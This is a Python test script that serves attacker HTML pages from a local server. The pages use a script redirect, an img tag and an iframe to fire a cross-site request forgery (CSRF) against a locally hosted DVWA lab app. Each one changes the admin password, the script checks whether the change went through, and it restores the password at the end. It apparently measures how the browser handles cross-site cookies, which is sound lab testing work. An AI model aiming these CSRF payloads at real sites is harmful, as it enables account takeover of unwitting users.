import re
import threading
from http.server import BaseHTTPRequestHandler, HTTPServer
from urllib.parse import quote
import requests
from playwright.sync_api import sync_playwright

APP = "http://localhost:8080"
USER, PW, NEW_PW = "admin", "password", "Replay#12345"
ATTACK = (f"{APP}/vulnerabilities/csrf/?password_new={quote(NEW_PW, safe='')}"
          f"&password_conf={quote(NEW_PW, safe='')}&Change=Change")

PAGES = {
    "/nav.html":    f"<html><body><script>location.href='{ATTACK}'</script></body></html>",
    "/img.html":    f"<html><body><img src='{ATTACK}'></body></html>",
    "/iframe.html": f"<html><body><iframe src='{ATTACK}'></iframe></body></html>",
}

class Handler(BaseHTTPRequestHandler):
    def do_GET(self):
        body = PAGES.get(self.path)
        if body is None:
            self.send_response(404); self.end_headers(); return
        self.send_response(200)
        self.send_header("Content-Type", "text/html")
        self.end_headers()
        self.wfile.write(body.encode())
    def log_message(self, *a):
        pass

server = HTTPServer(("127.0.0.1", 9000), Handler)
threading.Thread(target=server.serve_forever, daemon=True).start()

# ---------- oracle helpers (plain HTTP, independent of the browser) ----------
def login(user, pw):
    s = requests.Session()
    s.cookies.set("security", "low")
    page = s.get(APP + "/login.php")
    m = re.search(r"name=['\"]user_token['\"]\s+value=['\"]([^'\"]+)['\"]", page.text)
    r = s.post(APP + "/login.php", allow_redirects=True,
               data={"username": user, "password": pw, "Login": "Login",
                     "user_token": m.group(1) if m else ""})
    return s, ("logout.php" in r.text)

def password_is(pw):
    return login(USER, pw)[1]

def restore():
    if password_is(PW):
        return True
    s, ok = login(USER, NEW_PW)
    if ok:
        s.get(APP + "/vulnerabilities/csrf/", allow_redirects=False,
              params={"password_new": PW, "password_conf": PW, "Change": "Change"})
    return password_is(PW)

TESTS = [
    ("cross-site, top-level navigation", "http://127.0.0.1:9000", "/nav.html"),
    ("cross-site, <img> request",        "http://127.0.0.1:9000", "/img.html"),
    ("cross-site, <iframe> request",     "http://127.0.0.1:9000", "/iframe.html"),
    ("CONTROL same-site, <img> request", "http://localhost:9000", "/img.html"),
]

try:
    print("Starting password state OK:", restore())
    with sync_playwright() as p:
        browser = p.chromium.launch(headless=False)
        print("Browser:", browser.version)
        ctx = browser.new_context()
        page = ctx.new_page()
        page.goto(APP + "/login.php")
        page.fill("input[name=username]", USER)
        page.fill("input[name=password]", PW)
        page.click("input[name=Login]")
        page.goto(APP + "/security.php")
        page.select_option("select[name=security]", "low")
        page.click("input[name=seclev_submit]")
        print("Browser cookies:", [c["name"] for c in ctx.cookies()])
        print()
        for label, origin, path in TESTS:
            restore()
            attacker = ctx.new_page()
            attacker.goto(origin + path)
            attacker.wait_for_timeout(2500)
            changed = password_is(NEW_PW)
            print(f"{label:36s} password changed: {changed}")
            attacker.close()
        browser.close()
finally:
    print()
    print("Password restored:", restore())